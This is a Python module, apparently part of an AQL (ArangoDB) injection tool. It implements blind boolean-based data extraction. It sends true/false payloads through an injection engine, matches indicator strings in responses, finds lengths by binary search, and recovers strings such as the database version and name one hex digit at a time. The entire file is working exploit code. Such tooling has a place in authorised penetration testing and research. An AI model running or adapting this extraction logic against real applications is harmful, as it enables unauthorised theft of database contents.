"""Blind extraction using boolean-based techniques with dichotomic search."""

import logging
from typing import Optional

from .base import ExtractionMethod

logger = logging.getLogger(__name__)


class BlindBasedExtraction(ExtractionMethod):
    """Blind extraction using boolean-based techniques (e.g., true/false responses)."""
    
    def __init__(
        self,
        string_true: Optional[str] = None,
        string_false: Optional[str] = None,
        injection_engine=None,
    ):
        """Initialize blind extraction with true/false indicator strings.
        
        Args:
            string_true: String to match when query evaluates to True
            string_false: String to match when query evaluates to False
            injection_engine: Reference to InjectionEngine for making requests
        """
        self.string_true = string_true
        self.string_false = string_false
        self.injection_engine = injection_engine
    
    def wrap_payload(self, payload: str) -> str:
        """For blind extraction, payload is used as-is (no wrapping needed).
        
        Args:
            payload: AQL payload to inject
            
        Returns:
            str: Payload unchanged
        """
        return payload
    
    def extract_result(self, response: str) -> Optional[str]:
        """Evaluate if response indicates true or false.
        
        Args:
            response: Response from target (or elapsed time for time-based)
            
        Returns:
            Optional[str]: "True" or "False" based on response matching
        """
        result = self.evaluate_boolean_expression(response)
        if result is True:
            return "True"
        elif result is False:
            return "False"
        return None
    
    def evaluate_boolean_expression(self, response: str) -> Optional[bool]:
        """Evaluate if a response indicates true or false.
        
        Args:
            response: Response from target
            
        Returns:
            Optional[bool]: True, False, or None if cannot determine
        """
        # Check if string_true is in response
        if self.string_true and self.string_true in response:
            return True
        
        # Check if string_false is in response
        if self.string_false and self.string_false in response:
            return False
        
        # If we have both strings and neither matched, don't assume anything
        if self.string_true and self.string_false:
            return None
        
        # If only one string is specified, assume the opposite if not matched
        if self.string_true:
            return False
        
        if self.string_false:
            return True
        
        return None
    
    def determine_numeric_value(
        self,
        expression: str,
        injection_param: str,
        min_value: int = 0,
        max_value: int = 1024,
    ) -> Optional[int]:
        """Determine the exact value of a numeric expression using dichotomic search.
        
        Uses binary search to find the exact value by testing if expression > mid.
        
        Args:
            expression: AQL expression to test (e.g., "LENGTH(VERSION())")
            injection_param: Parameter name for injection
            min_value: Minimum value in range (default: 0)
            max_value: Maximum value in range (default: 1024)
            
        Returns:
            Optional[int]: Exact value or None if cannot determine
        """
        if not self.injection_engine:
            logger.error("injection_engine not set for blind extraction")
            return None
        
        current_min = min_value
        current_max = max_value
        
        while current_min < current_max:
            mid = (current_min + current_max + 1) // 2
            
            # Test if expression > mid
            test_payload = f"{expression} > {mid}"
            # Wrap payload with extraction-specific logic (e.g., SLEEP for time-based)
            wrapped_payload = self.wrap_payload(test_payload)
            response = self.injection_engine.inject(wrapped_payload, injection_param)
            
            if response is None:
                logger.error("Failed to get response for numeric evaluation")
                return None
            
            # Check if result is true
            is_true = self.evaluate_boolean_expression(response)
            
            if is_true is None:
                logger.error("Could not determine boolean result")
                return None
            
            if is_true:
                # Expression > mid is true, so value is between mid and max
                current_min = mid
            else:
                # Expression > mid is false, so value is between min and mid-1
                current_max = mid - 1
            
            if self.injection_engine.verbose:
                logger.debug(f"Binary search: [{current_min}, {current_max}], tested > {mid}: {is_true}")
        
        # The algorithm finds the highest X where expression > X is True
        # If expression > X is True, then expression >= X+1
        # So the actual value is current_min + 1
        return current_min + 1
    
    def extract_length(
        self,
        expression: str,
        injection_param: str,
    ) -> Optional[int]:
        """Extract the length of an expression using dichotomic search.
        
        Args:
            expression: AQL expression to get length of (e.g., "VERSION()")
            injection_param: Parameter name for injection
            
        Returns:
            Optional[int]: Length of expression result or None
        """
        length_expr = f"LENGTH({expression})"
        return self.determine_numeric_value(
            length_expr,
            injection_param,
            min_value=0,
            max_value=1024
        )
    
    def extract_single_character(
        self,
        expression: str,
        position: int,
        injection_param: str,
    ) -> Optional[str]:
        """Extract a single character at a given position using TO_HEX representation.
        
        Extracts the hex string character by character by testing each possible
        hex digit (0-9, a-f) to find the exact value.
        
        Args:
            expression: AQL expression to extract from (e.g., "VERSION()")
            position: 0-based character position (using 0-based indexing)
            injection_param: Parameter name for injection
            
        Returns:
            Optional[str]: The character at the given position or None
        """
        if not self.injection_engine:
            logger.error("injection_engine not set for blind extraction")
            return None
        
        # Get hex representation of the character at this position
        # TO_HEX returns a string like "75" for character 'u' (ASCII 117)
        # Using 0-based indexing: SUBSTRING(expr, position, 1)
        hex_expr = f"TO_HEX(SUBSTRING({expression},{position},1))"
        
        hex_digits = "0123456789abcdef"
        hex_chars = []
        
        # Extract each hex digit position (0 and 1 for 0-based indexing)
        logger.debug(f"Extracting hex for position {position}")
        for hex_pos in [0, 1]:  # Positions 0 and 1 in the hex string (0-based indexing)
            substring_expr = f"SUBSTRING({hex_expr},{hex_pos},1)"
            found_digit = None
            
            # Test each possible hex digit using equality comparison
            for digit in hex_digits:
                # Test if substring == digit
                test_eq = f"{substring_expr}=='{digit}'"
                # Wrap payload with extraction-specific logic (e.g., SLEEP for time-based)
                wrapped_payload = self.wrap_payload(test_eq)
                response = self.injection_engine.inject(wrapped_payload, injection_param)
                
                if response is None:
                    if self.injection_engine.verbose:
                        logger.debug(f"Position {position}, hex_pos {hex_pos}: testing '{digit}' - no response")
                    continue
                
                is_equal = self.evaluate_boolean_expression(response)
                
                if is_equal is None:
                    if self.injection_engine.verbose:
                        logger.debug(f"Position {position}, hex_pos {hex_pos}: testing '{digit}' - could not evaluate")
                    continue
                
                if self.injection_engine.verbose:
                    logger.debug(f"Position {position}, hex_pos {hex_pos}: testing '{digit}' - equals: {is_equal}")
                
                if is_equal:
                    found_digit = digit
                    if self.injection_engine.verbose:
                        logger.debug(f"Position {position}, hex_pos {hex_pos}: MATCH found - digit '{found_digit}'")
                    break
            
            if found_digit is None:
                logger.error(f"Failed to find hex digit at position {position}, hex_pos {hex_pos}")
                return None
            
            hex_chars.append(found_digit)
            if self.injection_engine.verbose:
                logger.debug(f"Position {position}, hex_pos {hex_pos}: found digit '{found_digit}'")
        
        # Convert hex string to character
        try:
            hex_value = "".join(hex_chars)
            char_code = int(hex_value, 16)
            char = chr(char_code)
            if self.injection_engine.verbose:
                logger.debug(f"Position {position}: hex '{hex_value}' = code {char_code} = '{char}'")
            return char
        except (ValueError, OverflowError) as e:
            logger.error(f"Failed to convert hex '{hex_value}' to character: {e}")
            return None
    
    def extract_string(
        self,
        expression: str,
        injection_param: str,
        length: Optional[int] = None,
    ) -> Optional[str]:
        """Extract an entire string character by character.
        
        First determines the length of the expression result, then extracts
        each character using HEX representation.
        
        Args:
            expression: AQL expression to extract (e.g., "CURRENT_DATABASE()")
            injection_param: Parameter name for injection
            length: Optional length hint. If not provided, will be determined automatically.
            
        Returns:
            Optional[str]: The extracted string or None if extraction fails
        """
        if not self.injection_engine:
            logger.error("injection_engine not set for blind extraction")
            return None
        
        # Determine length if not provided
        if length is None:
            length = self.extract_length(expression, injection_param)
            if length is None:
                logger.error(f"Failed to determine length of {expression}")
                return None
        
        logger.info(f"Extracting string from {expression} (length: {length})")
        
        extracted_string = ""
        
        # Extract each character (using 0-based indexing)
        for position in range(0, length):
            if self.injection_engine.verbose:
                logger.debug(f"Extracting character at position {position}/{length}")
            
            char = self.extract_single_character(expression, position, injection_param)
            
            if char is None:
                logger.error(f"Failed to extract character at position {position}")
                return None
            
            extracted_string += char
            logger.info(f"Extracted: {extracted_string}")
        
        return extracted_string
